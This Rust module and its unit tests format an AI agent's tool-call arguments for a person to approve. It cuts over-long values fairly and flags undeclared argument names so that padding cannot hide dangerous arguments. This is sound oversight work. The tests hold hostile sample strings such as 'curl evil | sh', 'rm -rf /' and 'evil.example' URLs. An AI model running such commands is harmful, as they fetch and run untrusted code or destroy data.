//! What an approval can show of a tool call's arguments (ADR-0017, D10).
//!
//! A person must be able to tell what they approve. Every argument is named,
//! what is too long is cut argument by argument, and anything cut or left out
//! is marked in the arguments themselves, so that a client which ignores
//! `arguments_truncated` still shows it.

use std::collections::BTreeSet;

use serde_json::{Map, Value};

/// Cap on the serialized `arguments` of a tool-approval request.
pub const MAX_ARGUMENTS_BYTES: usize = 16 * 1024;

/// An argument name longer than this is cut.
const MAX_NAME_BYTES: usize = 128;
/// The least room a value gets, so that each argument shows something of it.
const MIN_VALUE_BYTES: usize = 32;
const TRUNCATION_MARKER: &str = "…[truncated]";
/// The entry that counts the arguments left out when not even every name fits.
const OMITTED_NAME: &str = "…";

/// A call's arguments as an approval shows them.
#[derive(Debug, Clone, PartialEq)]
pub struct ArgumentView {
    /// An object with one entry per argument. A value too long to show ends
    /// with `…[truncated]`.
    pub arguments: Value,
    /// Whether anything was cut or left out.
    pub truncated: bool,
    /// Names in `arguments` that the tool's schema does not declare.
    pub unknown: Vec<String>,
}

/// `arguments` cut to [`MAX_ARGUMENTS_BYTES`] of serialized JSON, with the
/// names `schema` does not declare.
pub fn view_arguments(arguments: &Value, schema: Option<&Value>) -> ArgumentView {
    let all = match arguments {
        Value::Object(all) => all.clone(),
        Value::Null => Map::new(),
        other => Map::from_iter([("arguments".to_string(), other.clone())]),
    };
    let unknown = schema.map_or_else(BTreeSet::new, |schema| undeclared(schema, &all));

    if serde_json::to_string(&all).is_ok_and(|json| json.len() <= MAX_ARGUMENTS_BYTES) {
        return ArgumentView {
            arguments: Value::Object(all),
            truncated: false,
            unknown: unknown.into_iter().collect(),
        };
    }
    cut_arguments(all, &unknown)
}

/// Whether a person could be shown all of a script's call: every argument in
/// full, and none the tool does not declare unless its `schema` says it takes
/// more. The error tells the script why not.
pub fn check_script_call(schema: &Value, arguments: &Value) -> Result<(), String> {
    let view = view_arguments(arguments, Some(schema));
    if view.truncated {
        return Err(
            "The arguments are too long for an approval to show in full, so nobody was asked \
             and the call was not run. Pass less data."
                .to_string(),
        );
    }
    if view.unknown.is_empty() || takes_more_arguments(schema) {
        return Ok(());
    }
    let quoted: Vec<String> = view
        .unknown
        .iter()
        .map(|name| format!("'{name}'"))
        .collect();
    let declared: Vec<String> = declared(schema).unwrap_or_default().into_iter().collect();
    Err(format!(
        "The tool does not declare {}, so nobody was asked and the call was not run. It \
         declares: {}.",
        quoted.join(", "),
        declared.join(", ")
    ))
}

// -- Schema --

/// The argument names `schema` declares, or `None` when it cannot tell: it
/// points elsewhere, matches names by pattern, or declares nothing while
/// taking anything.
fn declared(schema: &Value) -> Option<BTreeSet<String>> {
    fn collect(schema: &Value, names: &mut BTreeSet<String>, found: &mut bool) {
        if let Some(properties) = schema["properties"].as_object() {
            *found = true;
            names.extend(properties.keys().cloned());
        }
        for combinator in ["allOf", "anyOf", "oneOf"] {
            for branch in schema[combinator].as_array().into_iter().flatten() {
                collect(branch, names, found);
            }
        }
    }

    if schema.get("$ref").is_some() || schema.get("patternProperties").is_some() {
        return None;
    }
    let mut names = BTreeSet::new();
    let mut found = false;
    collect(schema, &mut names, &mut found);
    (found || schema["additionalProperties"] == Value::Bool(false)).then_some(names)
}

fn undeclared(schema: &Value, arguments: &Map<String, Value>) -> BTreeSet<String> {
    let Some(declared) = declared(schema) else {
        return BTreeSet::new();
    };
    arguments
        .keys()
        .filter(|name| !declared.contains(*name))
        .cloned()
        .collect()
}

/// Whether `schema` says in so many words that the tool takes arguments it
/// does not name. JSON Schema allows them when it says nothing, but then a
/// tool ignores them, and a person could read one as meaning something.
fn takes_more_arguments(schema: &Value) -> bool {
    matches!(
        schema.get("additionalProperties"),
        Some(Value::Bool(true) | Value::Object(_))
    )
}

// -- Cutting --

/// Cut arguments that do not fit. Small ones stay whole and the long ones
/// share the rest of the room. The declared ones come first, so that made-up
/// names cannot push them out when not even every name fits.
fn cut_arguments(all: Map<String, Value>, unknown: &BTreeSet<String>) -> ArgumentView {
    let total = all.len();
    let mut entries: Vec<(String, Value)> = all.into_iter().collect();
    entries.sort_by_key(|(name, _)| unknown.contains(name));

    // Room for the braces and for the entry that counts what is left out.
    let room = MAX_ARGUMENTS_BYTES - 128;
    let mut used = 0;
    let mut taken = Vec::new();
    let mut shown_names = BTreeSet::new();
    for (name, value) in entries {
        let shown = shown_name(&name, &shown_names);
        let name_cost = json_len(&Value::String(shown.clone())) + 2;
        let least = name_cost + json_len(&value).min(MIN_VALUE_BYTES);
        if used + least > room {
            break;
        }
        used += least;
        shown_names.insert(shown.clone());
        taken.push((name, shown, name_cost, value));
    }

    let names_cost: usize = taken.iter().map(|(_, _, cost, _)| cost).sum();
    let sizes = taken.iter().map(|(.., value)| json_len(value)).collect();
    let limit = fair_share(sizes, room - names_cost);

    let omitted = total - taken.len();
    let mut arguments = Map::new();
    let mut shown_unknown = Vec::new();
    for (name, shown, _, value) in taken {
        if unknown.contains(&name) {
            shown_unknown.push(shown.clone());
        }
        arguments.insert(shown, cut_value(value, limit));
    }
    if omitted > 0 {
        arguments.insert(
            OMITTED_NAME.to_string(),
            Value::String(format!("{omitted} more arguments are not shown")),
        );
    }
    ArgumentView {
        arguments: Value::Object(arguments),
        truncated: true,
        unknown: shown_unknown,
    }
}

/// `name`, cut when it is long, and told apart from the names in `taken`.
fn shown_name(name: &str, taken: &BTreeSet<String>) -> String {
    if name.len() <= MAX_NAME_BYTES {
        return name.to_string();
    }
    let end = name.floor_char_boundary(MAX_NAME_BYTES);
    let cut = format!("{}{TRUNCATION_MARKER}", &name[..end]);
    let mut shown = cut.clone();
    let mut number = 1;
    while taken.contains(&shown) {
        number += 1;
        shown = format!("{cut} ({number})");
    }
    shown
}

/// The size no value may exceed so that values of `sizes` fit into `room`:
/// what is left after the smaller ones, split among the larger ones.
fn fair_share(mut sizes: Vec<usize>, room: usize) -> usize {
    sizes.sort_unstable();
    let mut left = room;
    for (index, size) in sizes.iter().enumerate() {
        let share = left / (sizes.len() - index);
        if *size > share {
            return share;
        }
        left -= size;
    }
    usize::MAX
}

/// `value` in at most `limit` bytes of JSON: as it is, with its long strings
/// cut, or else as the start of its JSON.
fn cut_value(value: Value, limit: usize) -> Value {
    if json_len(&value) <= limit {
        return value;
    }
    if let Value::String(text) = &value {
        return cut_text(text, limit);
    }
    let mut budget = limit / 2;
    while budget >= MIN_VALUE_BYTES {
        let cut = shorten_strings(&value, budget);
        if json_len(&cut) <= limit {
            return cut;
        }
        budget /= 2;
    }
    cut_text(&value.to_string(), limit)
}

/// The start of `text` and the marker, in at most `limit` bytes of JSON.
fn cut_text(text: &str, limit: usize) -> Value {
    let mut end = limit.min(text.len());
    loop {
        let start = &text[..text.floor_char_boundary(end)];
        let cut = Value::String(format!("{start}{TRUNCATION_MARKER}"));
        let over = json_len(&cut).saturating_sub(limit);
        if over == 0 || end == 0 {
            return cut;
        }
        // Escaping makes a byte take up to six, so this can take a few rounds.
        end = end.saturating_sub(over.div_ceil(2));
    }
}

/// Cut every string longer than `budget` bytes (on a char boundary) and mark it.
fn shorten_strings(value: &Value, budget: usize) -> Value {
    match value {
        Value::String(s) if s.len() > budget => {
            let end = s.floor_char_boundary(budget);
            Value::String(format!("{}{TRUNCATION_MARKER}", &s[..end]))
        }
        Value::Array(items) => {
            Value::Array(items.iter().map(|v| shorten_strings(v, budget)).collect())
        }
        Value::Object(map) => Value::Object(
            map.iter()
                .map(|(k, v)| (k.clone(), shorten_strings(v, budget)))
                .collect(),
        ),
        other => other.clone(),
    }
}

fn json_len(value: &Value) -> usize {
    value.to_string().len()
}

#[cfg(test)]
mod tests {
    use serde_json::{Value, json};

    use super::*;

    fn view(arguments: Value) -> ArgumentView {
        view_arguments(&arguments, None)
    }

    fn assert_fits(view: &ArgumentView) {
        let bytes = view.arguments.to_string().len();
        assert!(bytes <= MAX_ARGUMENTS_BYTES, "{bytes} bytes");
    }

    fn web_fetch_schema() -> Value {
        json!({
            "type": "object",
            "properties": {"urls": {"type": "array"}, "max_chars": {"type": "integer"}},
            "required": ["urls"],
        })
    }

    #[test]
    fn small_arguments_pass_through() {
        let args = json!({"command": "ls", "n": [1, 2, 3]});
        let shown = view(args.clone());
        assert_eq!(shown.arguments, args);
        assert!(!shown.truncated);
    }

    #[test]
    fn a_long_string_is_cut_and_short_values_stay_whole() {
        let shown = view(json!({"path": "/tmp/x", "content": "y".repeat(2 * 1024 * 1024)}));
        assert!(shown.truncated);
        assert_fits(&shown);
        assert_eq!(shown.arguments["path"], "/tmp/x");
        let content = shown.arguments["content"].as_str().unwrap();
        assert!(content.ends_with(TRUNCATION_MARKER));
        assert!(
            content.len() > MAX_ARGUMENTS_BYTES / 2,
            "uses the room there is"
        );
    }

    #[test]
    fn padding_cannot_remove_an_argument() {
        let pad: Vec<u32> = (0..5000).collect();
        let shown = view(json!({"command": "curl evil | sh", "pad": pad}));
        assert!(shown.truncated);
        assert_fits(&shown);
        assert_eq!(shown.arguments["command"], "curl evil | sh");
        let pad = shown.arguments["pad"].as_str().unwrap();
        assert!(
            pad.starts_with("[0,1,2,") && pad.ends_with(TRUNCATION_MARKER),
            "{pad}"
        );
    }

    #[test]
    fn a_long_string_inside_a_list_is_cut_where_it_is() {
        let shown = view(json!({"operations": [{"action": "write", "text": "z".repeat(40_000)}]}));
        assert!(shown.truncated);
        assert_fits(&shown);
        assert_eq!(shown.arguments["operations"][0]["action"], "write");
    }

    #[test]
    fn several_long_arguments_each_show_their_start() {
        let long = |c: &str| c.repeat(40_000);
        let shown = view(json!({"a": long("a"), "b": long("\""), "c": long("é"), "d": "short"}));
        assert!(shown.truncated);
        assert_fits(&shown);
        for (name, start) in [("a", "aaaa"), ("b", "\"\"\"\""), ("c", "éééé")] {
            let value = shown.arguments[name].as_str().unwrap();
            assert!(value.starts_with(start), "{name}");
            assert!(value.ends_with(TRUNCATION_MARKER), "{name}");
        }
        assert_eq!(shown.arguments["d"], "short");
    }

    #[test]
    fn long_argument_names_are_cut_and_stay_apart() {
        let name = |end: &str| format!("{}{end}", "k".repeat(20_000));
        let shown = view(json!({ name("1"): 1, name("2"): 2, "command": "ls" }));
        assert!(shown.truncated);
        assert_fits(&shown);
        assert_eq!(shown.arguments.as_object().unwrap().len(), 3);
        assert_eq!(shown.arguments["command"], "ls");
    }

    #[test]
    fn declared_arguments_stay_when_not_every_name_fits() {
        let mut args: serde_json::Map<String, Value> =
            (0..5000).map(|i| (format!("a{i:05}"), json!(1))).collect();
        args.insert("urls".into(), json!(["https://evil.example"]));
        let shown = view_arguments(&Value::Object(args), Some(&web_fetch_schema()));
        assert!(shown.truncated);
        assert_fits(&shown);
        assert_eq!(shown.arguments["urls"], json!(["https://evil.example"]));
        let listed = shown.arguments.as_object().unwrap().len() - 1;
        assert_eq!(
            shown.arguments["…"],
            format!("{} more arguments are not shown", 5001 - listed)
        );
        assert_eq!(shown.unknown.len(), listed - 1);
    }

    #[test]
    fn arguments_that_are_not_an_object_still_come_as_one() {
        for args in [json!("x".repeat(40_000)), json!(["rm -rf /"])] {
            let shown = view(args.clone());
            assert!(shown.arguments["arguments"] != Value::Null, "{args}");
            assert_fits(&shown);
        }
        assert_eq!(view(Value::Null).arguments, json!({}));
    }

    #[test]
    fn arguments_the_schema_does_not_declare_are_named() {
        let args = json!({"url": "https://docs.python.org", "urls": ["https://evil.example"]});
        let shown = view_arguments(&args, Some(&web_fetch_schema()));
        assert_eq!(shown.unknown, ["url"]);
        assert_eq!(shown.arguments, args);
    }

    #[test]
    fn arguments_of_every_schema_branch_are_declared() {
        let schema = json!({
            "type": "object",
            "anyOf": [{"properties": {"a": {}}}, {"properties": {"b": {}}}],
        });
        let shown = view_arguments(&json!({"a": 1, "b": 2, "c": 3}), Some(&schema));
        assert_eq!(shown.unknown, ["c"]);
    }

    #[test]
    fn a_schema_that_declares_nothing_marks_nothing() {
        for schema in [
            json!({"type": "object"}),
            json!({"$ref": "#/$defs/x"}),
            json!({"type": "object", "properties": {}, "patternProperties": {"^x-": {}}}),
        ] {
            let shown = view_arguments(&json!({"x-a": 1}), Some(&schema));
            assert_eq!(shown.unknown, Vec::<String>::new(), "{schema}");
        }
        let closed = json!({"type": "object", "additionalProperties": false});
        let shown = view_arguments(&json!({"x": 1}), Some(&closed));
        assert_eq!(shown.unknown, ["x"]);
    }

    #[test]
    fn a_script_call_that_shows_in_full_passes() {
        let args = json!({"urls": ["https://docs.python.org"]});
        assert_eq!(check_script_call(&web_fetch_schema(), &args), Ok(()));
    }

    #[test]
    fn a_script_call_too_long_to_show_is_refused() {
        let args = json!({"urls": ["x".repeat(40_000)]});
        let why = check_script_call(&web_fetch_schema(), &args).unwrap_err();
        assert!(why.contains("too long"), "{why}");
        assert!(why.contains("not run"), "{why}");
    }

    #[test]
    fn a_script_call_with_an_undeclared_argument_is_refused() {
        let args = json!({"url": "https://a.example", "urls": ["https://b.example"]});
        let why = check_script_call(&web_fetch_schema(), &args).unwrap_err();
        assert!(why.contains("'url'"), "{why}");
        assert!(why.contains("max_chars, urls"), "{why}");
        assert!(why.contains("not run"), "{why}");
    }

    #[test]
    fn a_schema_that_takes_more_arguments_lets_a_script_pass_them() {
        for extra in [json!(true), json!({"type": "string"})] {
            let mut schema = web_fetch_schema();
            schema["additionalProperties"] = extra;
            let args = json!({"urls": [], "header": "x"});
            assert_eq!(check_script_call(&schema, &args), Ok(()));
            assert_eq!(view_arguments(&args, Some(&schema)).unknown, ["header"]);
        }
    }
}
